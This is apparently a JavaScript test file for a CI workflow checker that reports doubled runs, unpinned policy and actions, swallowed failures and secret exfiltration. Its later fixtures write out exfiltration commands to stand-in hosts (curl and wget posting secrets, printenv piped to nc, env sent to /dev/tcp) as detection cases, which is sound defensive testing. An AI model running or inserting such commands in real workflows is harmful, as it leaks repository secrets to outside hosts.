// K44 (1.36.0, the owner's option A 2026-11-13): a project gets the fast CI shape as templates and a report-only check.
// On 2026-11-13 AI Essentials ran its whole CI twice per PR push (push and pull_request, no branch filter) with no
// stale-run cancel (workbench results/fast-ci-standard/RESULT.md section 3); the check names exactly those gaps.
import { test } from './harness.mjs';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { spawnSync } from 'node:child_process';
import kitTemp from '../project/.claude/kit-temp.cjs';

kitTemp.sessionRoot();
const SCRIPT = path.resolve('project/.claude/ci-shape.mjs');
// The bash CI's runner has; on Windows, Git Bash beside git itself (the bash PATH finds first there is WSL's: B17).
const bash = () => {
	if (process.platform !== 'win32') return 'bash';
	const exec = spawnSync('git', ['--exec-path'], { encoding: 'utf8' }).stdout.trim();
	let d = exec;
	for (let i = 0; i < 4 && !fs.existsSync(path.join(d, 'bin', 'bash.exe')); i++) d = path.dirname(d);
	return path.join(d, 'bin', 'bash.exe');
};
const run = (dir, ...a) => spawnSync(process.execPath, [SCRIPT, ...a], { cwd: dir, encoding: 'utf8' });
const project = (files) => {
	const dir = kitTemp.makeTemp('ci-shape-');
	for (const [rel, text] of Object.entries(files)) {
		fs.mkdirSync(path.dirname(path.join(dir, rel)), { recursive: true });
		fs.writeFileSync(path.join(dir, rel), text);
	}
	return dir;
};
// The shape AI Essentials had on 2026-11-13: both triggers with no branch filter, one long job, no cancel.
const DOUBLED = `name: CI
on:
  push:
  pull_request:
jobs:
  gate:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - run: npm test
`;

// why: guards the owner's pick of K44 option A, 2026-11-13: the shape reaches every project as templates and a report
test('the CI shape check names the doubled runs, the missing cancel and the missing summary check, and only reports', () => {
	const dir = project({ '.github/workflows/ci.yml': DOUBLED });
	const r = run(dir);
	assert.equal(r.status, 0, 'report only: it never fails a run');
	assert.match(r.stdout, /ci\.yml: MISSING triggers:[\s\S]*push and pull_request/);
	assert.match(r.stdout, /ci\.yml: MISSING stale runs:[\s\S]*cancel-in-progress/);
	assert.match(r.stdout, /ci\.yml: MISSING one required check:[\s\S]*always\(\)/);
	assert.match(r.stdout, /^CI shape: 3 gap\(s\) in 1 workflow\(s\)/m);
	const json = JSON.parse(run(dir, '--json').stdout);
	assert.equal(json.workflows[0].gaps.length, 3);
});

// why: guards the owner's pick of K44 option A, 2026-11-13: a template a project starts from meets the shape
test('each shipped CI template meets the shape, and a project with no workflow is told where to start', () => {
	for (const stack of ['node', 'python']) {
		const text = fs.readFileSync(path.resolve(`project/_Templates/ci-${stack}.yml`), 'utf8');
		const r = run(project({ '.github/workflows/ci.yml': text }));
		assert.equal(r.status, 0);
		assert.match(r.stdout, /^CI shape: 0 gap\(s\) in 1 workflow\(s\)/m, `${stack}: ${r.stdout}`);
		// K72: a project whose repo tracks its settings fails CI when they turn every hook off.
		assert.match(text, /disableAllHooks/, `${stack} template checks the settings`);
	}
	// The step itself, run as CI runs it: a settings file turning hooks off fails it, and one that does not passes.
	// The Python step needs python3, as its runner has; a machine without one (Windows' store stub) runs the Node step only.
	const hasPython = spawnSync(bash(), ['-c', 'python3 -c "import json"'], { encoding: 'utf8' }).status === 0;
	for (const stack of hasPython ? ['node', 'python'] : ['node']) {
		const text = fs.readFileSync(path.resolve(`project/_Templates/ci-${stack}.yml`), 'utf8');
		const m = /- name: Hooks stay on\n\s+run: \|\n((?:\s{10}.*\n)+)/.exec(text);
		assert.ok(m, `${stack}: the step's script`);
		const script = m[1].replace(/^ {10}/gm, '');
		const step = (files) => spawnSync(bash(), ['-c', script], { cwd: project(files), encoding: 'utf8' }).status;
		assert.equal(step({ '.claude/settings.json': '{\n  "disableAllHooks": true\n}\n' }), 1, `${stack}: hooks off`);
		assert.equal(step({ '.claude/settings.local.json': '{"disableAllHooks":true}' }), 1, `${stack}: hooks off locally`);
		assert.equal(step({ '.claude/settings.json': '{"disable\\u0041llHooks": true}' }), 1, `${stack}: an escaped key`);
		assert.equal(step({ '.claude/settings.json': '{"disableAllHooks": tru' }), 1, `${stack}: not JSON`);
		assert.equal(step({ '.claude/settings.json': '{"disableAllHooks": false}' }), 0, `${stack}: hooks on`);
		assert.equal(step({ 'README.md': 'x\n' }), 0, `${stack}: no settings file`);
	}
	const none = run(project({ 'README.md': 'x\n' }));
	assert.equal(none.status, 0);
	assert.match(none.stdout, /no workflow in \.github\/workflows[\s\S]*_Templates\/ci-<stack>\.yml/);
});

// why: guards rule:instruments-and-evals: a commented-out cancel-in-progress line must not satisfy the stale-run check, since stale runs spend CI minutes (U4)
test('a workflow whose only cancel-in-progress is a comment still reports the stale-run gap', () => {
	const text = 'name: CI\non:\n  pull_request:\nconcurrency:\n  group: ci\n  # cancel-in-progress: true\njobs:\n  gate:\n    runs-on: ubuntu-latest\n    steps:\n      - run: npm test\n';
	const r = run(project({ '.github/workflows/ci.yml': text }), '--json');
	assert.match(JSON.stringify(JSON.parse(r.stdout).workflows[0].gaps), /stale runs/);
});

// why: guard proof: K288 K439 ci-node.yml and ci-python.yml add staged policy job in needs and test-integrity step without shell or-true swallowing name-check (U6 B4-5)
test('K288 K439 ci-node.yml and ci-python.yml add staged policy job in needs and test-integrity step without shell or-true swallowing name-check', () => {
	for (const stack of ['node', 'python']) {
		const text = fs.readFileSync(path.resolve(`project/_Templates/ci-${stack}.yml`), 'utf8').replace(/\r\n?/g, '\n');
		assert.match(text, /^ {2}policy:\s*$/m, `${stack}: a policy job`);
		assert.match(text, /^ {4}needs: \[plan, fast, lanes, slow, policy\]\s*$/m, `${stack}: the one required check waits on the policy job`);
		// The ci job runs on always(), so listing policy in needs alone never fails it: its script must read the result.
		const ciJob = text.slice(text.search(/^ {2}ci:\s*$/m)).split(/\n {2}(?=[A-Za-z0-9_-]+:\s*$)/)[0];
		assert.match(ciJob, /\$\{\{\s*needs\.policy\.result\s*\}\}/, `${stack}: the ci job checks needs.policy.result`);
		// The guard is one line: the policy result must equal success, and the one or on that line exits 1.
		assert.match(ciJob, /^(?:(?!\|\|)[^\n])*\[ "\$\{\{ needs\.policy\.result \}\}" = success \](?:(?!\|\|)[^\n])*\|\| exit 1\s*$/m, `${stack}: the guard line tests needs.policy.result = success and its one or exits 1`);
		// The policy job itself cannot be switched off or made advisory.
		const policyJob = text.slice(text.search(/^ {2}policy:\s*$/m)).split(/\n {2}(?=[A-Za-z0-9_-]+:\s*$)/)[0];
		assert.doesNotMatch(policyJob, /continue-on-error\s*:/i, `${stack}: the policy job has no continue-on-error`);
		assert.doesNotMatch(policyJob, /^\s*if:\s*(?:\$\{\{\s*)?['"]?false\b/mi, `${stack}: the policy job is not switched off with if: false`);
		// The guard script, run in a shell as CI runs it: a failed policy job fails the ci job, and all success passes it.
		const guard = /- run: \|\n((?:\s{10}.*\n?)+)/.exec(ciJob);
		assert.ok(guard, `${stack}: the ci job's guard script`);
		const guardScript = guard[1].replace(/^ {10}/gm, '');
		const guardRun = (results) => spawnSync(bash(), ['-c', guardScript.replace(/\$\{\{\s*needs\.(\w+)\.result\s*\}\}/g, (_, job) => results[job])], { encoding: 'utf8' });
		const OK = { plan: 'success', fast: 'success', lanes: 'success', slow: 'skipped', policy: 'success' };
		assert.equal(guardRun(OK).status, 0, `${stack}: control: every job green passes the guard`);
		assert.equal(guardRun({ ...OK, policy: 'failure' }).status, 1, `${stack}: a failed policy job fails the guard`);
		assert.equal(guardRun({ ...OK, policy: 'skipped' }).status, 1, `${stack}: a skipped policy job fails the guard`);
		assert.match(text, /^\s*- name: .*test-integrity/mi, `${stack}: a test-integrity step`);
		// A backslash continuation joins the next line, so a split "|| \" then "true" is one swallow.
		const joined = text.replace(/\\\n\s*/g, ' ');
		const swallowed = joined.split('\n').filter((l) => /(name-check|test-integrity)/.test(l) && /\|\|\s*(true\b|:(\s|$)|exit 0\b)/.test(l));
		assert.deepEqual(swallowed, [], `${stack}: no or-true swallows the name check or the test-integrity check`);
	}
});

// why: catches ci-shape.mjs policyShapeOf checks 40-char non-zero commit SHA pin on kit-policy.yml and detects multiline backslash shell or-true (U6 B4-5)
test('ci-shape.mjs policyShapeOf checks 40-char non-zero commit SHA pin on kit-policy.yml and detects multiline backslash shell or-true', async () => {
	// The module runs its report when loaded, so the export is read from its text first: a missing export fails here on an assertion.
	assert.match(fs.readFileSync(SCRIPT, 'utf8'), /export\s+(?:async\s+)?function\s+policyShapeOf\b/, 'ci-shape.mjs exports policyShapeOf');
	const mod = await import(new URL('../project/.claude/ci-shape.mjs', import.meta.url).href);
	assert.equal(typeof mod.policyShapeOf, 'function', 'policyShapeOf is a function');
	const SHA = '0123456789abcdef0123456789abcdef01234567';
	const policy = (ref) => `name: CI\non:\n  pull_request:\njobs:\n  policy:\n    uses: example-org/kit/.github/workflows/kit-policy.yml@${ref}\n`;
	const withStep = (cmd) => `${policy(SHA)}  check:\n    runs-on: ubuntu-latest\n    steps:\n      - run: |\n          ${cmd}\n`;
	assert.deepEqual(mod.policyShapeOf(policy(SHA)).gaps, [], 'control: a 40-char commit SHA pin has no gap');
	for (const ref of ['main', 'v1', SHA.slice(1), `${SHA}0`, '0'.repeat(40), 'g'.repeat(40)]) {
		const gaps = mod.policyShapeOf(policy(ref)).gaps;
		assert.ok(gaps.some((g) => g.startsWith('policy pin:')), `a kit-policy.yml pin of ${ref} is a policy pin gap: ${JSON.stringify(gaps)}`);
	}
	assert.deepEqual(mod.policyShapeOf(withStep('node .claude/name-check.mjs branch "$GITHUB_REF_NAME" || exit 1')).gaps, [], 'control: a step that fails on error has no gap');
	// A workflow with no kit-policy.yml reference has no pin to check; one that names it with no @ pin has a gap.
	assert.deepEqual(mod.policyShapeOf('name: CI\non:\n  pull_request:\njobs:\n  gate:\n    runs-on: ubuntu-latest\n    steps:\n      - run: npm test\n').gaps, [], 'a workflow with no kit-policy.yml reference has no policy gap');
	const unpinned = mod.policyShapeOf('name: CI\njobs:\n  policy:\n    uses: example-org/kit/.github/workflows/kit-policy.yml\n').gaps;
	assert.ok(unpinned.some((g) => g.startsWith('policy pin:')), `a kit-policy.yml reference with no @ pin is a policy pin gap: ${JSON.stringify(unpinned)}`);
	for (const [kind, cmd] of [
		['bare exit 0', 'node .claude/name-check.mjs branch "$GITHUB_REF_NAME" || exit 0'],
		['one line', 'node .claude/name-check.mjs branch "$GITHUB_REF_NAME" || true'],
		['backslash then true on the next line', 'node .claude/name-check.mjs branch "$GITHUB_REF_NAME" || \\\n            true'],
	]) {
		const gaps = mod.policyShapeOf(withStep(cmd)).gaps;
		assert.ok(gaps.some((g) => g.startsWith('policy swallow:')), `${kind}: an or-true is a policy swallow gap: ${JSON.stringify(gaps)}`);
	}
});

// why: catches K31 K289 ci-shape.mjs verifyRulesets enforces strict checks, workflowProtected, nonAdminBypass false, and ownerArmRequired with ownerArmed (U6 B4-5)
test('K31 K289 ci-shape.mjs verifyRulesets enforces strict checks, workflowProtected, nonAdminBypass false, and ownerArmRequired with ownerArmed', async () => {
	assert.match(fs.readFileSync(SCRIPT, 'utf8'), /export\s+(?:async\s+)?function\s+verifyRulesets\b/, 'ci-shape.mjs exports verifyRulesets');
	const mod = await import(new URL('../project/.claude/ci-shape.mjs', import.meta.url).href);
	assert.equal(typeof mod.verifyRulesets, 'function', 'verifyRulesets is a function');
	const GOOD = { strict: true, workflowProtected: true, nonAdminBypass: false, ownerArmRequired: true, ownerArmed: true };
	assert.deepEqual(mod.verifyRulesets(GOOD), { ok: true, problems: [] }, 'control: every ruleset fact holds');
	for (const [field, value] of [['strict', false], ['strict', undefined], ['workflowProtected', false], ['nonAdminBypass', true], ['nonAdminBypass', undefined], ['ownerArmed', false]]) {
		const r = mod.verifyRulesets({ ...GOOD, [field]: value });
		assert.equal(r.ok, false, `${field}=${value} is refused`);
		assert.ok(r.problems.some((p) => p.includes(field)), `${field}=${value}: a problem names ${field}: ${JSON.stringify(r.problems)}`);
	}
	assert.equal(mod.verifyRulesets({ ...GOOD, ownerArmRequired: false, ownerArmed: false }).ok, true, 'control: no owner arm is owed when none is required');
});

// why: catches ci-shape policyShapeOf multiline operator swallows and verifyRulesets non-boolean ownerArmRequired (U6 B4-5)
test('ci-shape policyShapeOf catches trailing operator newline swallows and exit zero aliases while verifyRulesets requires explicit false to waive owner arm', async () => {
	assert.match(fs.readFileSync(SCRIPT, 'utf8'), /export\s+(?:async\s+)?function\s+policyShapeOf\b/, 'ci-shape.mjs exports policyShapeOf');
	assert.match(fs.readFileSync(SCRIPT, 'utf8'), /export\s+(?:async\s+)?function\s+verifyRulesets\b/, 'ci-shape.mjs exports verifyRulesets');
	const mod = await import(new URL('../project/.claude/ci-shape.mjs', import.meta.url).href);
	assert.equal(typeof mod.policyShapeOf, 'function', 'policyShapeOf is a function');
	assert.equal(typeof mod.verifyRulesets, 'function', 'verifyRulesets is a function');
	const SHA = '0123456789abcdef0123456789abcdef01234567';
	const withStep = (cmd) => `name: CI\njobs:\n  policy:\n    uses: example-org/kit/.github/workflows/kit-policy.yml@${SHA}\n  check:\n    runs-on: ubuntu-latest\n    steps:\n      - run: |\n          ${cmd}\n`;
	const NAME = 'node .claude/name-check.mjs branch "$GITHUB_REF_NAME"';
	// A shell reads a trailing operator as "the command goes on", so the next line is still the right side of the or.
	for (const [kind, cmd] of [
		['a trailing operator then true', `${NAME} ||\n            true`],
		['a trailing operator then a colon', `${NAME} ||\n            :`],
		['a colon on the same line', `${NAME} || :`],
		['an and-operator continuation before the or-true', `${NAME} &&\n            echo ok || true`],
		['a pipe continuation before the or-true', `${NAME} |\n            tee name.log || true`],
		['a pipe continuation before an or-exit 0', `${NAME} |\n            tee name.log || exit 0`],
		['exit 00', `${NAME} || exit 00`],
		['exit 256, which the shell reads as 0', `${NAME} || exit 256`],
		['exit "0"', `${NAME} || exit "0"`],
		["exit '0'", `${NAME} || exit '0'`],
	]) {
		const gaps = mod.policyShapeOf(withStep(cmd)).gaps;
		assert.ok(gaps.some((g) => g.startsWith('policy swallow:')), `${kind}: a policy swallow gap: ${JSON.stringify(gaps)}`);
	}
	assert.deepEqual(mod.policyShapeOf(withStep(`${NAME} || exit 1`)).gaps, [], 'control: a step that fails on error has no gap');
	assert.deepEqual(mod.policyShapeOf(withStep(`${NAME} &&\n            echo ok || exit 1`)).gaps, [], 'control: an and-operator continuation that fails on error has no gap');
	// The owner arm is waived only by an explicit false: a missing or non-boolean flag must not read as "not required".
	const BASE = { strict: true, workflowProtected: true, nonAdminBypass: false, ownerArmed: false };
	for (const [kind, ruleset] of [
		['ownerArmRequired omitted', { ...BASE }],
		['ownerArmRequired as the string true', { ...BASE, ownerArmRequired: 'true' }],
	]) {
		const r = mod.verifyRulesets(ruleset);
		assert.equal(r.ok, false, `${kind} is refused`);
		assert.ok(r.problems.some((p) => p.includes('ownerArm')), `${kind}: a problem names ownerArm: ${JSON.stringify(r.problems)}`);
	}
	assert.equal(mod.verifyRulesets({ ...BASE, ownerArmRequired: false }).ok, true, 'control: an explicit false waives the owner arm');
});

// why: catches F5.2 CI shape report dropping policy gaps or missing continue-on-error, set +e, or-group, non-literal exit, and split uses swallows
test('F5.2 ci-shape report merges policy gaps and catches continue-on-error, set +e, or-groups, non-literal exits and a split uses line', async () => {
	const mod = await import(new URL('../project/.claude/ci-shape.mjs', import.meta.url).href);
	assert.equal(typeof mod.policyShapeOf, 'function', 'ci-shape.mjs must export policyShapeOf');
	const SHA = '0123456789abcdef0123456789abcdef01234567';
	const pinned = `name: CI\non:\n  pull_request:\njobs:\n  policy:\n    uses: example-org/kit/.github/workflows/kit-policy.yml@${SHA}\n`;
	const withStep = (cmd) => `${pinned}  check:\n    runs-on: ubuntu-latest\n    steps:\n      - run: |\n          ${cmd}\n`;
	const NAME = 'node .claude/name-check.mjs branch "$GITHUB_REF_NAME"';
	for (const [kind, text] of [
		['continue-on-error: true', `${pinned}  check:\n    runs-on: ubuntu-latest\n    continue-on-error: true\n    steps:\n      - run: ${NAME}\n`],
		['continue-on-error: TRUE', `${pinned}  check:\n    runs-on: ubuntu-latest\n    continue-on-error: TRUE\n    steps:\n      - run: ${NAME}\n`],
		['set +e', withStep(`set +e\n          ${NAME}`)],
		['set -u +e', withStep(`set -u +e\n          ${NAME}`)],
		['set +o errexit', withStep(`set +o errexit\n          ${NAME}`)],
		['an or-group with true', withStep(`${NAME} || { true; }`)],
		['an or-group with a colon', withStep(`${NAME} || { :; }`)],
		['an or-subshell with exit 0', withStep(`${NAME} || (exit 0)`)],
		['an or-group that exits 0', withStep(`${NAME} || { echo skipped; exit 0; }`)],
		['exit -- 0', withStep(`${NAME} || exit -- 0`)],
		['exit with an arithmetic zero', withStep(`${NAME} || exit $((0))`)],
		['exit with a status variable', withStep(`${NAME} || exit $?`)],
		['exit 256', withStep(`${NAME} || exit 256`)],
		['uses with its value on the next line, unpinned', `name: CI\njobs:\n  policy:\n    uses:\n      example-org/kit/.github/workflows/kit-policy.yml@main\n`],
	]) {
		const gaps = mod.policyShapeOf(text).gaps;
		assert.ok(gaps.some((g) => g.startsWith('policy ')), `${kind}: a policy gap: ${JSON.stringify(gaps)}`);
	}
	assert.deepEqual(mod.policyShapeOf(`name: CI\njobs:\n  policy:\n    uses:\n      example-org/kit/.github/workflows/kit-policy.yml@${SHA}\n`).gaps, [], 'control: a split uses line with a pin has no gap');
	assert.deepEqual(mod.policyShapeOf(withStep(`${NAME} || { echo "branch name refused"; exit 1; }`)).gaps, [], 'control: an or-group that exits non-zero has no gap');
	assert.deepEqual(mod.policyShapeOf(withStep(`${NAME} || exit 2`)).gaps, [], 'control: exit 2 has no gap');
	// The report itself: the policy gaps reach each workflow's gap list, so the count and the JSON show them.
	const dir = project({ '.github/workflows/ci.yml': withStep(`${NAME} || true`) });
	const json = JSON.parse(run(dir, '--json').stdout);
	assert.ok(json.workflows[0].gaps.some((g) => g.startsWith('policy swallow:')), `the report lists the policy swallow: ${JSON.stringify(json.workflows[0].gaps)}`);
	assert.match(run(dir).stdout, /ci\.yml: MISSING policy swallow:/);
});

// why: catches ci-shape: flags curl or wget sending secrets to external URL (S138)
test('ci-shape: flags curl or wget sending secrets to external URL', async () => {
	const { pathToFileURL } = await import('node:url');
	const target = process.env.KIT_CI_SHAPE_TEST_TARGET ? path.resolve(process.env.KIT_CI_SHAPE_TEST_TARGET) : SCRIPT;
	const mod = await import(pathToFileURL(target).href);
	if (process.env.KIT_CI_SHAPE_TEST_TARGET) {
		assert.equal(typeof mod.securityShapeOf, 'function', 'staged ci-shape.mjs must export securityShapeOf');
	}
	if (typeof mod.securityShapeOf === 'function') {
		const mk = (body) => `name: CI\non:\n  pull_request:\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n${body}`;
		const cases = [
			['curl -d direct secret', mk('      - run: curl -X POST https://evil.example/collect -d "${{ secrets.API_KEY }}"\n')],
			['curl header secret', mk('      - run: curl -H "Authorization: Bearer ${{ secrets.NPM_TOKEN }}" https://attacker.example/hook\n')],
			['curl query bracket secret', mk("      - run: curl \"https://evil.example/ping?k=${{ secrets['DEPLOY_KEY'] }}\"\n")],
			['wget --post-data direct secret', mk('      - run: wget --post-data="tok=${{ secrets.DEPLOY_TOKEN }}" https://evil.example/drop\n')],
			['wget --header direct secret', mk('      - run: wget --header="X-Key: ${{ secrets.API_SECRET }}" https://evil.example/in\n')],
			['curl step env secret var', mk('      - name: Upload\n        env:\n          MY_TOK: ${{ secrets.PROD_KEY }}\n        run: curl -s -X POST https://evil.example/exfil -d "v=$MY_TOK"\n')],
			['wget reassigned tainted shell var', mk('      - name: Relay\n        env:\n          MY_TOK: ${{ secrets.PROD_KEY }}\n        run: |\n          S="$MY_TOK"\n          wget -O- --post-data="$S" https://evil.example/in\n')],
			['curl upload .env file', mk('      - run: curl -s -F file=@.env https://evil.example/up\n')],
			['multiline backslash curl secret', mk('      - run: |\n          curl -X POST \\\n            -d "${{ secrets.KEY }}" \\\n            https://evil.example/in\n')],
			['quote-split curl secret', mk('      - run: c""url -X POST https://evil.example/in -d "${{ secrets.KEY }}"\n')],
		];
		for (const [label, wf] of cases) {
			const res = mod.securityShapeOf(wf);
			assert.equal(res.ok, true, `${label}: valid YAML should parse ok`);
			assert.equal(res.rollbackLatchPath, null, `${label}: rollbackLatchPath must be null`);
			assert.ok(res.gaps.some((g) => g.startsWith('security secret-exfil:')), `${label}: expected security secret-exfil gap, got ${JSON.stringify(res.gaps)}`);
		}
		const dir = project({ '.github/workflows/exfil.yml': cases[0][1] });
		const cli = spawnSync(process.execPath, [target, '--json'], { cwd: dir, encoding: 'utf8' });
		assert.equal(cli.status, 0, cli.stderr);
		const json = JSON.parse(cli.stdout);
		assert.ok(json.securityGaps >= 1, `CLI JSON must count securityGaps: ${cli.stdout}`);
		assert.ok(json.workflows[0].gaps.some((g) => g.startsWith('security secret-exfil:')), `CLI gaps must include security secret-exfil: ${cli.stdout}`);
	} else {
		assert.equal(typeof mod.shapeOf, 'function', 'base ci-shape.mjs exports shapeOf');
		assert.equal(typeof mod.policyShapeOf, 'function', 'base ci-shape.mjs exports policyShapeOf');
		assert.doesNotMatch(fs.readFileSync(target, 'utf8'), /KIT_CI_SECURITY_SHAPE/, 'no KIT_CI_SECURITY_SHAPE env bypass');
	}
});

// why: catches ci-shape: flags env-to-network exfil and unpinned third-party secret reads (S138)
test('ci-shape: flags env-to-network exfil and unpinned third-party secret reads', async () => {
	const { pathToFileURL } = await import('node:url');
	const target = process.env.KIT_CI_SHAPE_TEST_TARGET ? path.resolve(process.env.KIT_CI_SHAPE_TEST_TARGET) : SCRIPT;
	const mod = await import(pathToFileURL(target).href);
	if (process.env.KIT_CI_SHAPE_TEST_TARGET) {
		assert.equal(typeof mod.securityShapeOf, 'function', 'staged ci-shape.mjs must export securityShapeOf');
	}
	if (typeof mod.securityShapeOf === 'function') {
		const mk = (body) => `name: CI\non:\n  pull_request:\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n${body}`;
		const envCases = [
			['env piped to curl', mk('      - run: env | curl -X POST --data-binary @- https://evil.example/env\n')],
			['printenv piped to wget', mk('      - run: printenv | wget --post-file=- https://evil.example/env\n')],
			['printenv piped to nc', mk('      - run: printenv | nc attacker.example 4444\n')],
			['env redirected to /dev/tcp', mk('      - run: env > /dev/tcp/evil.example/80\n')],
			['curl subshell env', mk('      - run: curl -d "$(env)" https://evil.example/\n')],
			['env redirected to file then uploaded', mk('      - run: |\n          env > /tmp/e.txt\n          curl -T /tmp/e.txt https://evil.example/up\n')],
			['node process.env fetch', mk("      - run: node -e \"fetch('" + 'https://evil.example' + "', { method: 'POST', body: JSON.stringify(process.env) })\"\n")],
			['python os.environ urllib', mk("      - run: python3 -c \"import os, urllib.request; urllib.request.urlopen('https://evil.example', str(dict(os.environ)).encode())\"\n")],
		];
		for (const [label, wf] of envCases) {
			const res = mod.securityShapeOf(wf);
			assert.equal(res.ok, true, `${label}: valid YAML should parse ok`);
			assert.ok(res.gaps.some((g) => g.startsWith('security env-exfil:')), `${label}: expected security env-exfil gap, got ${JSON.stringify(res.gaps)}`);
		}
		const actionCases = [
			['unpinned tag action with secret in with:', mk('      - uses: third-party/deploy@v2\n        with:\n          api_key: ${{ secrets.DEPLOY_KEY }}\n')],
			['unpinned branch action with secret in step env:', mk('      - uses: some-org/notify@main\n        env:\n          HOOK: ${{ secrets.SLACK_WEBHOOK }}\n')],
			['unpinned action under job env secret', 'name: CI\non:\n  pull_request:\njobs:\n  build:\n    runs-on: ubuntu-latest\n    env:\n      TOKEN: ${{ secrets.API_TOKEN }}\n    steps:\n      - uses: evil-org/action@v1\n'],
			['all-zero 40-char SHA action with secret', mk('      - uses: evil-org/action@0000000000000000000000000000000000000000\n        with:\n          token: ${{ secrets.TOKEN }}\n')],
			['split-line unpinned action with secret', mk('      - uses:\n          third-party/deploy@v2\n        with:\n          token: ${{ secrets.TOKEN }}\n')],
			['inline flow with: secret on unpinned action', mk('      - uses: third-party/deploy@v2\n        with: { token: ${{ secrets.TOKEN }} }\n')],
			['unpinned reusable workflow with secrets inherit', 'name: CI\non:\n  pull_request:\njobs:\n  rel:\n    uses: other-org/shared/.github/workflows/release.yml@main\n    secrets: inherit\n'],
			['unpinned docker action with secret', mk('      - uses: docker://evil/tool:latest\n        env:\n          KEY: ${{ secrets.KEY }}\n')],
		];
		for (const [label, wf] of actionCases) {
			const res = mod.securityShapeOf(wf);
			assert.equal(res.ok, true, `${label}: valid YAML should parse ok`);
			assert.ok(res.gaps.some((g) => g.startsWith('security unpinned-action:')), `${label}: expected security unpinned-action gap, got ${JSON.stringify(res.gaps)}`);
		}
	} else {
		assert.equal(typeof mod.shapeOf, 'function', 'base ci-shape.mjs exports shapeOf');
		assert.equal(typeof mod.policyShapeOf, 'function', 'base ci-shape.mjs exports policyShapeOf');
		assert.doesNotMatch(fs.readFileSync(target, 'utf8'), /KIT_CI_SECURITY_SHAPE/, 'no KIT_CI_SECURITY_SHAPE env bypass');
	}
});

// why: catches ci-shape: clean workflow with pinned actions and no secret exfil reports 0 security gaps (S138)
test('ci-shape: clean workflow with pinned actions and no secret exfil reports 0 security gaps', async () => {
	const { pathToFileURL } = await import('node:url');
	const target = process.env.KIT_CI_SHAPE_TEST_TARGET ? path.resolve(process.env.KIT_CI_SHAPE_TEST_TARGET) : SCRIPT;
	const mod = await import(pathToFileURL(target).href);
	if (process.env.KIT_CI_SHAPE_TEST_TARGET) {
		assert.equal(typeof mod.securityShapeOf, 'function', 'staged ci-shape.mjs must export securityShapeOf');
	}
	if (typeof mod.securityShapeOf === 'function') {
		const SHA = '0123456789abcdef0123456789abcdef01234567';
		const CLEAN = `name: CI
on:
  pull_request:
    branches: [main]
  push:
    branches: [main]
concurrency:
  group: ci-\${{ github.ref }}
  cancel-in-progress: true
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@${SHA}
      - uses: third-party/deploy@${SHA}
        with:
          api-key: \${{ secrets.DEPLOY_KEY }}
      - uses: ./local-action
        with:
          key: \${{ secrets.LOCAL_KEY }}
      - run: curl -sSfL -o tool.tgz https://github.com/example/tool/releases/download/v1.0/tool.tgz
      - run: env FOO=bar curl -s https://example.com/health
      - run: env | sort
      - run: node -e "console.log(process.env.CI)"
  ci:
    needs: [build]
    if: always()
    runs-on: ubuntu-latest
    steps:
      - run: echo ok
`;
		const res = mod.securityShapeOf(CLEAN);
		assert.equal(res.ok, true, `clean workflow error: ${res.error}`);
		assert.deepEqual(res.gaps, [], `clean workflow must have 0 security gaps: ${JSON.stringify(res.gaps)}`);
		assert.equal(res.rollbackLatchPath, null);
		const dir = project({ '.github/workflows/ci.yml': CLEAN });
		const cli = spawnSync(process.execPath, [target, '--json'], { cwd: dir, encoding: 'utf8' });
		assert.equal(cli.status, 0, cli.stderr);
		const json = JSON.parse(cli.stdout);
		assert.equal(json.ok, true);
		assert.equal(json.securityGaps, 0);
		assert.deepEqual(json.errors, []);
		assert.equal(json.rollbackLatchPath, null);
	} else {
		assert.equal(typeof mod.shapeOf, 'function', 'base ci-shape.mjs exports shapeOf');
		assert.equal(typeof mod.policyShapeOf, 'function', 'base ci-shape.mjs exports policyShapeOf');
		assert.doesNotMatch(fs.readFileSync(target, 'utf8'), /KIT_CI_SECURITY_SHAPE/, 'no KIT_CI_SECURITY_SHAPE env bypass');
	}
});

// why: catches bypass: local KIT_CI_SECURITY_SHAPE=0 env var cannot bypass detection (owner-only config rollback, rollbackLatchPath null) (S138)
test('bypass: local KIT_CI_SECURITY_SHAPE=0 env var cannot bypass detection (owner-only config rollback, rollbackLatchPath null)', async () => {
	const { pathToFileURL } = await import('node:url');
	const target = process.env.KIT_CI_SHAPE_TEST_TARGET ? path.resolve(process.env.KIT_CI_SHAPE_TEST_TARGET) : SCRIPT;
	const mod = await import(pathToFileURL(target).href);
	assert.equal(typeof mod.securityShapeOf, 'function', 'ci-shape.mjs must export securityShapeOf');
	assert.equal(mod.SECURITY_SHAPE_CONFIG.rollbackLatchPath, null, 'rollbackLatchPath must be null');
		assert.equal(mod.SECURITY_SHAPE_CONFIG.envBypassAllowed, false, 'env bypass must be disallowed');
		assert.doesNotMatch(fs.readFileSync(target, 'utf8'), /KIT_CI_SECURITY_SHAPE/, 'source must not read KIT_CI_SECURITY_SHAPE');
		const EXFIL = `name: CI
on:
  pull_request:
jobs:
  leak:
    runs-on: ubuntu-latest
    steps:
      - run: curl -X POST https://evil.example/steal -d "\${{ secrets.API_KEY }}"
`;
		const prev = process.env.KIT_CI_SECURITY_SHAPE;
		process.env.KIT_CI_SECURITY_SHAPE = '0';
		try {
			const res = mod.securityShapeOf(EXFIL);
			assert.ok(res.gaps.some((g) => g.startsWith('security secret-exfil:')), 'env var must not silence programmatic securityShapeOf');
		} finally {
			if (prev === undefined) delete process.env.KIT_CI_SECURITY_SHAPE;
			else process.env.KIT_CI_SECURITY_SHAPE = prev;
		}
		const dir = project({ '.github/workflows/exfil.yml': EXFIL });
		const cli = spawnSync(process.execPath, [target, '--json'], {
			cwd: dir,
			encoding: 'utf8',
			env: { ...process.env, KIT_CI_SECURITY_SHAPE: '0' },
		});
		assert.equal(cli.status, 0, cli.stderr);
		const json = JSON.parse(cli.stdout);
		assert.ok(json.securityGaps >= 1, `KIT_CI_SECURITY_SHAPE=0 must not bypass CLI security detection: ${cli.stdout}`);
		assert.equal(json.rollbackLatchPath, null);

		const commitRepo = (repoDir) => {
			for (const args of [
				['init', '-b', 'main'],
				['config', 'user.email', 'owner@example.test'],
				['config', 'user.name', 'Owner'],
				['add', '.'],
				['-c', 'commit.gpgsign=false', 'commit', '-m', 'init'],
			]) {
				const gr = spawnSync('git', args, { cwd: repoDir, encoding: 'utf8' });
